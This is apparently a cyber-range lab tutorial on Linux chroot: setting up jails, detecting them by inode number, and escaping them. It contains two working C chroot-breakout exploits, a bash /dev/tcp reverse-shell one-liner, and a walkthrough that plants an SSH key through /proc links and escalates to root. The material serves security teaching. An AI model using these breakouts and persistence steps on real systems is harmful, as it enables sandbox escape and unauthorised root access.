## **INTRODUCTION**

Chroot, short for "change root", is a system call on Linux that changes the apparent root directory for the current running process and its children, effectively isolating it from the rest of the filesystem. Chroot was first introduced in 1979.

Interestingly, the first article about jailbreaks was released around 1999 mentioning chroot majorly. Later on in 2000, FreeBSD expanded the concept of chroot and released the jail command. In 2002, Nicolas Boiteux described how to create a jail on Linux. By 2005, Sun released Solaris Containers described as "Chroot on Steroids". And for the best part yet, in 2008, LXC adopted the container terminology, leading to the birth of Docker as it's known today.

Docker, being a modern containerization platform, is built upon and extends the principles of chroot. This shows how important chroot is important in the world of containerization.

In this scenario, I'll walk you through how to set up a chroot environment, explain in detail two ways of exploiting chroot, and take you through a lab covering some exciting stuff I noticed during my research around chroot.

## **LAB ACCESS GUIDELINES**

To support completion of this scenario, you are provided with a Kali VM that can be used for receiving reverse connections.

Browser-based access is provided via the web service for GUI and ssh service for webshell.

|   |   |   |   |
|---|---|---|---|
|VM|IP|Username|Password|
|Kali|192.168.125.30|rangeadmin|password_CR1|
|Server|192.168.125.40|||

For VPN access steps see the Rules section.

## **SETTING UP THE ENVIRONMENT MANUALLY**

Login to Kali VM with the provided credentials, open a new terminal. We're going to first mimic a root directory filesystem inside a folder called **chroot_env**.

```
mkdir -p chroot_env/{bin,dev,etc,home,lib,lib64,media,mnt,opt,proc,root,run,sbin,srv,sys,tmp,usr,var}
cd chroot_env
ls
```

![](https://cdn.cyberranges.com/public/user/66d06d0f24a7000095466217/2d0948a7_2024-07-30_12-50.png)

The next thing we'll do is to add common programs used on day-to-day to the respective directories. These will be the only binaries that will be available in the chroot environment.

```
list=($(which {id,whoami,hostname,ifconfig,ls,cat,touch,file,bash,sh,cp,mv}))
for i in $list; do cp -v --parents $i .; done
```

![](https://cdn.cyberranges.com/public/user/66d06d0f24a7000095466217/9f2ef8f3_2024-07-30_15-47.png)

We're using an array that is calling `which` on all binaries using brace expansion. This is an extremely easy command to run as compared to calling `which` on individual binaries. Another thing you notice is, that using the `parents` flag with the `cp` command makes work a lot easier as it creates nested directories that did not exist before e.g `/usr/bin`.

```
which id; which whoami; which cat
which {id,whoami,cat}
```

![](https://cdn.cyberranges.com/public/user/66d06d0f24a7000095466217/406d44db_2024-07-30_13-44.png)

Notice the error produced when trying to copy `ls` earlier? That's because `ls` is aliased, meaning the `which` command doesn't point it to a directory hence the error.

```
alias ls
```

![](https://cdn.cyberranges.com/public/user/66d06d0f24a7000095466217/4df8600e_2024-07-30_13-54.png)

We can copy `ls` manually to its designated directory.

```
cp /usr/bin/ls usr/bin
ls usr/bin
```

![](https://cdn.cyberranges.com/public/user/66d06d0f24a7000095466217/27e75813_2024-07-30_14-00.png)

The next thing we're going to do is to copy the libraries needed to run these binaries. Remember most binaries on Linux are dynamically compiled mainly because of memory usage, as dynamically compiled binaries use very little space compared to statically compiled binaries.

```
list=($(which {id,whoami,hostname,ifconfig,cat,touch,file,bash,sh,cp,mv}))
for i in ${list[@]}; do cp -v --parents $(ldd $i | grep -oP "/lib.*[\d]" | cut -d " " -f1) .; done
```

![](https://cdn.cyberranges.com/public/user/66d06d0f24a7000095466217/a10f68f4_2024-07-30_16-26.png)

We can now do the same for the **ls** binary.

```
cp -v --parents $(ldd /usr/bin/ls | grep -oP "/lib.*[\d]" | cut -d " " -f1) .
```

![](https://cdn.cyberranges.com/public/user/66d06d0f24a7000095466217/e87a2c7a_2024-07-30_16-32.png)

One thing to consider is, to prevent unnecessary problems later on, we can copy the binaries in `/usr/bin` and `/usr/sbin` to `/bin` instead of having to modify the `$PATH` environment variable inside chroot.

```
cp usr/{sbin/*,bin/*} bin
ls bin
```

![](https://cdn.cyberranges.com/public/user/66d06d0f24a7000095466217/99664408_2024-07-31_12-14.png)

Another important thing is to create a dummy **/dev/null** file for I/O operations.

```
touch dev/null
```

![](https://cdn.cyberranges.com/public/user/66d06d0f24a7000095466217/b18ef57e_2024-07-30_17-04.png)

That being done, we can now try to spawn the chroot environment.

```
cd
sudo su
chroot chroot_env /bin/bash
id
```

![](https://cdn.cyberranges.com/public/user/66d06d0f24a7000095466217/562a33ff_2024-07-31_12-19.png)

You notice that on running `id`, there isn't a specification of which user the userID points to. We can try it on the local machine to see the difference.

```
sudo su
chroot chroot_env /bin/bash
id
exit
id
```

![](https://cdn.cyberranges.com/public/user/66d06d0f24a7000095466217/1b4eee64_2024-07-31_12-23.png)

To solve this issue, we need to populate the `passwd` file inside the chroot directory.

```
echo $(head -n1 /etc/passwd) > chroot_env/etc/passwd
chroot chroot_env /bin/bash
id
```

![](https://cdn.cyberranges.com/public/user/66d06d0f24a7000095466217/9df9b996_2024-07-31_12-28.png)

That works! Now for the gid and groups, we just need to do the same for **groups**.

```
exit
head -n1 /etc/group
echo $(head -n1 /etc/group) > chroot_env/etc/group
chroot chroot_env /bin/bash
id
```

![](https://cdn.cyberranges.com/public/user/66d06d0f24a7000095466217/081f039e_2024-08-01_10-08.png)

That's done. Now we have a fully working chroot environment. To avoid the consistent hustle of setting up the environment manually, you can opt to use a Linux utility called `debootstrap`. Debootstrap is a tool used to create minimal Debian-based environments by pulling the core system into a directory.

## **SETTING UP THE ENVIRONMENT AUTOMATICALLY**

I have already done this section on your behalf as the VM does not have internet access. First things first would be to install it via the APT package manager.

> `The following dependency has already been installed on the server. The command has been provided for reference purposes only and you do not need to run the command again on the server.       NOTE: The VM does not have an Internet connection.`

![](https://cdn.cyberranges.com/public/user/66d06d0f24a7000095466217/914cb403_2024-08-01_11-03.png)

The next step would be to pull an Ubuntu image into a directory.

> The following dependency has already been installed on the server. The command has been provided for reference purposes only and you do not need to run the command again on the server.   
>   
> NOTE: The VM does not have an Internet connection.

```
debootstrap --no-check-gpg --arch=amd64 jammy jammy http://archive.ubuntu.com/ubuntu
```

![](https://cdn.cyberranges.com/public/user/66d06d0f24a7000095466217/d8feacda_2024-08-01_11-21.png)

The `no-check-gpg` flag disables checking GPG signatures of retrieved Release files. The `arch` flag tells it to set the target architecture as 64-bit. The next argument specifies the release of the Ubuntu distribution.

The following argument specifies the directory where the core system will be installed and created it. Finally, the URL points to where the distribution is being pulled from. Let's now check what happens when we chroot into that directory.

```
ls jammy
chroot jammy /bin/bash
uname -a
cat /etc/os-release
```

![](https://cdn.cyberranges.com/public/user/66d06d0f24a7000095466217/140404dd_2024-08-01_11-29.png)

We can see that everything is set up as if we were on the actual host. The user ID and group ID are all set. The kernel version and operating system information are all there. We can even proceed further to add a user to this chroot environment.

```
adduser user
Password: password
su - user
id
ls -la
```

![](https://cdn.cyberranges.com/public/user/66d06d0f24a7000095466217/bbe29323_2024-08-01_11-35.png)

Voila. Let's now have a look at identifying a chroot environment or ideally identifying a sandbox as well as something peculiar I realized when playing around chroot.

## **IDENTIFYING A CHROOT ENVIRONMENT**

Let's start by getting a reverse shell inside the environment. Open a new tab, and execute

```
 nc -nlvp 9001
```

![](https://cdn.cyberranges.com/public/user/66d06d0f24a7000095466217/4e5345f5_2024-08-01_11-50.png)

Then in the previous tab, we'll execute a bash command to get a reverse shell.

```
exit
clear
bash -c 'bash -i >& /dev/tcp/127.0.0.1/9001 0>&1'
```

![](https://cdn.cyberranges.com/public/user/66d06d0f24a7000095466217/c58ece01_2024-08-01_11-54.png)

In the next tab, we can see that we got a reverse shell.

```
id
ls /home
```

![](https://cdn.cyberranges.com/public/user/66d06d0f24a7000095466217/fc11aec0_2024-08-01_11-57.png)

Most people use `ischroot` to identify if they're in a chroot environment. But I don't quite like this method as it can sometimes give you false positives, especially if you're not the root user.

It works by returning 3 different exit codes. Below is a table showing what the different exit codes mean.

|   |   |
|---|---|
|Exit Code|Indication|
|0|Running in a chroot|
|1|Not running in a chroot|
|2|Maybe, maybe not|

In a new tab, we'll elevate our privileges to root on the host and execute `ischroot`.

```
sudo su
ischroot; echo $?
```

![](https://cdn.cyberranges.com/public/user/66d06d0f24a7000095466217/60035af8_2024-08-01_12-52.png)

We can see that it returns 1, which means we're not in a sandbox environment on the host, which is true. Let's go back to the previous tab and run `ischroot`.

```
ischroot; echo $?
```

![](https://cdn.cyberranges.com/public/user/66d06d0f24a7000095466217/b4709b3d_2024-08-01_12-50.png)

We can see that it returns 2, which means it's not quite sure if we're in a chroot environment or not. I personally prefer checking the inode number of the root directory (/). First of all, an inode, short for "index node", is a data structure that stores most of the essential information about a file or directory. Basically, what this means is, each file on Linux is assigned a unique inode and each inode has an inode number that is used to identify and access the inode. If you didn't know, file information such as the file size, permissions, and timestamps are stored within an inode.

If you're not in a chroot environment, the inode number of the root directory will always be 2, and the inode number of special directories like `/proc`, `/sys`and `/dev` will always be 1. To test this out, let's go to the last tab.

```
ls -di /
```

![](https://cdn.cyberranges.com/public/user/66d06d0f24a7000095466217/38c0aa59_2024-08-01_13-16.png)

The inode number is 2, meaning we're not in a sandbox. Let's run the same command in the previous tab.

```
ls -di /
```

![](https://cdn.cyberranges.com/public/user/66d06d0f24a7000095466217/8e0e7b98_2024-08-01_15-14.png)

The inode number is greater than 2, which means we're definitely in a sandbox. Take note of that number and go to the last tab.

```
cd ../
ls -di jammy
```

![](https://cdn.cyberranges.com/public/user/66d06d0f24a7000095466217/dcf72503_2024-08-01_15-24.png)

Notice the inode number is the same? What happens here is, the inode number of the directory pointing to the chroot environment will be the same inode number of the root directory inside the chroot environment and that makes sense. Let's now have a look at two ways of breaking out of a chroot environment with root permissions.

## **BREAKING OUT OF A CHROOT ENVIRONMENT**

We'll be writing some C code here. In the previous tab, change the current working directory to `/tmp`.

```
cd /tmp
echo -e "#include <stdlib.h>\n#include <unistd.h>\n#include <sys/stat.h>\n" > exp.c
echo -e "int main(void){\n\tmkdir(\"some_dir\", 0755);\n\tchroot(\"some_dir\");\n" >> exp.c
echo -e "\tint c;\n\tfor (c=0; c<1000; c++){\n\t\tchdir(\"..\");\n\t}" >> exp.c
echo -e "\n\tchroot(\".\");\n\tsystem(\"/bin/bash\");\n}" >> exp.c
cat exp.c
gcc exp.c -o exp
```

![](https://cdn.cyberranges.com/public/user/66d06d0f24a7000095466217/d3b4b1b7_2024-08-01_17-13.png)

What this code will do is it will create a directory, chroot into it, change to the previous directory a couple of times, chroot into the current working directory, and call `/bin/bash`. What happens here is, since two chroots cannot coexist in Linux, you'll be in a new chroot environment but the current working directory will point outside this newly created environment. Since your current working directory points outside the chroot environment when you switch to the previous directory enough times, the current working directory will point to the root directory on the host. At this point, calling `chroot` in this directory will break out of the previous chroot environment and onto the host.

Let's run this exploit.

```
ls -di /
./exp
id
ls -di /
```

![](https://cdn.cyberranges.com/public/user/66d06d0f24a7000095466217/1ef4f74a_2024-08-01_17-19.png)

We have successfully broken out of the chroot environment since the inode number of the root directory is 2. There's a catch here, some kernels update the current working directory when you chroot in a new environment. That being said, the approach will be a little different than what we had before.

```
echo -e "#include <stdlib.h>\n#include <unistd.h>\n#include <sys/stat.h>\n#include <fcntl.h>\n\nint main(void){" > exp2.c
echo -e "\tint fd;\n\tmkdir(\"some_dir\", 0755);\n\tfd = open(\".\", O_RDONLY);\n\tchroot(\"some_dir\");" >> exp2.c
echo -e "\tfchdir(fd);\n\tclose(fd);\n" >> exp2.c
echo -e "\tint c;\n\tfor (c=0; c<1000; c++){\n\t\tchdir(\"..\");\n\t}\n" >> exp2.c
echo -e "\tchroot(\".\");\n\tsystem(\"/bin/bash\");\n}" >> exp2.c
cat exp2.c
gcc exp2.c -o exp2
```

![](https://cdn.cyberranges.com/public/user/66d06d0f24a7000095466217/53a5505f_2024-08-02_10-54.png)

What this code will do is, it will create a directory, then create a file descriptor pointing to the current directory, chroot into the new environment, change the current working directory to the saved file descriptor, change the current directory to the previous working directory a couple of times and finally chroot into the current working directory. Since the said kernels will update the current working directory, saving the file descriptor of a directory outside the newly created chroot environment will do the trick just fine.

Let's run this exploit.

```
ls -di /
./exp2
id
ls -di /
```

![](https://cdn.cyberranges.com/public/user/66d06d0f24a7000095466217/fc388922_2024-08-02_10-59.png)

We have successfully broken out of the chroot environment as well. In this case, the kernel didn't update the current working directory, but we manually set it ourselves. Let's now have a look at the lab, to highlight the observation I made when playing around chroot, that dangles around the concept of the current working directory. Close the terminal.

## **LAB**

In this lab, we'll have a look at a binary. The idea is that this binary is running as a service on the other server, and the goal is to exploit it to gain code execution. Open a new terminal, and change the directory to `chall`.

```
cd chall
./chall
```

![](https://cdn.cyberranges.com/public/user/66d06d0f24a7000095466217/8eacded1_2024-08-02_12-21.png)

On sending a large input to the binary, it segfaults. To exploit this, you'd just need to overwrite the return address of the main function with the address of the win function that calls `system` and executes `/bin/bash`. I already provided a working exploit in Python that we're going to execute.

```
python3 exploit.py
id
ls -di /
```

![](https://cdn.cyberranges.com/public/user/66d06d0f24a7000095466217/32a7ed13_exploit.png)

As you can see, we got code execution. But the catch is that the inode number of the root directory is greater than 2, meaning we're in a sandbox environment. One cheesy thing we can do at this point is to list processes owned by our user and filter for the current working directory.

```
find /proc -user user -group user -ls 2>/dev/null | grep cwd
```

![](https://cdn.cyberranges.com/public/user/66d06d0f24a7000095466217/88b769a6_processes_own_by_user.png)

Notice we have processes pointing to `/home/user` and others pointing to `/home/rangeadmin/`? Let's check if the rangeadmin user exists by looking at the `/etc/passwd` file.

```
ls /home
cat /etc/passwd | grep sh$
```

![](https://cdn.cyberranges.com/public/user/66d06d0f24a7000095466217/de81ad32_2024-08-02_12-48.png)

That's funny. The only user with a home directory is `user`, and that's our current user. This could mean that rangeadmin is a user on the actual host. Let's change the directory to any of the processes who's current working directory points to `/home/rangeadmin`.

```
cd <pick any pointing to /home/rangeadmin>
ls -la
```

![](https://cdn.cyberranges.com/public/user/66d06d0f24a7000095466217/3ef0956d_proc_dir.png)

If our suspicions are true, then why are these files owned by user and not rangeadmin? Well, let's proceed and make conclusions later. Since we own the `.ssh` directory, we can write our public key to the authorized_keys file and see if we can ssh as that user on the actual host.

Let's open a new tab and generate a public and private key.

```
ssh-keygen -f key
cat key.pub
```

![](https://cdn.cyberranges.com/public/user/66d06d0f24a7000095466217/04f2cf5a_2024-08-02_13-03.png)

Let's copy this public key and in the previous tab, change the directory to `.ssh` and append it to the authorized_keys file.

```
cd .ssh
echo "<key>" >> authorized_keys
```

![](https://cdn.cyberranges.com/public/user/66d06d0f24a7000095466217/e6ed5d57_2024-08-02_14-29.png)

In the following tab, we'll set the permissions for the private key and attempt to ssh into the host.

```
rm -rf ~/.ssh/known_hosts
chmod 600 key
ssh -i key rangeadmin@192.168.125.40
id
ls -di /
```

![](https://cdn.cyberranges.com/public/user/66d06d0f24a7000095466217/920c7a73_ssh_login.png)

As you can see the inode number of the root directory is 2, meaning we're definitely on the host. Let's go a step further and check the sudoers permissions.

```
sudo -l
sudo su -
id
```

![](https://cdn.cyberranges.com/public/user/66d06d0f24a7000095466217/5c6cab07_2024-08-02_14-57.png)

And we're ultimately the root user on this server. This means we went from a low-privileged user inside a chroot environment to the highest-privileged user on the host. The reason we didn't try the chroot breakout strategy we discussed earlier is that you can't execute chroot if you're not a root user.

Back to making a conclusion. The reason we got a write primitive in the home directory of `rangeadmin` is we saw that those files and directories were owned by us. How did that happen? Well, the `/etc/passwd` file of the chroot environment only had user as an entry with the UID 1000. Remember when we mentioned about inodes, basically each file on the Linux system has a unique inode number which is used to point to the file's inode structure which contains things like the filename, file permissions, file size and things like that. When you think about file permissions, these would be mapped to a User ID and a Group ID, because then again, those are unique. Long story short, on the main host, each file in the home directory of `rangeadmin` was mapped to a User ID of 1000. In this case, in the chroot environment, since our User ID was 1000, Linux automatically assumed that we are the actual owners of the home directory and that is how we ended up getting the write primitive in the .ssh directory. Well, as they say, numbers don't lie, heck!

Another thing to note is, that the attack vector we used wouldn't have worked if `/proc` on the host was not mounted in the chroot environment, meaning we wouldn't have access to `/proc` inside chroot.

## **CONCLUSION**

Chroot is an amazing tool that provides a way to isolate a process and its children from the rest of the system by changing the perceived root directory. However, it's important to note that while `chroot` adds a layer of containment, you'd need to carefully configure the environment to avoid any breakouts to the host system.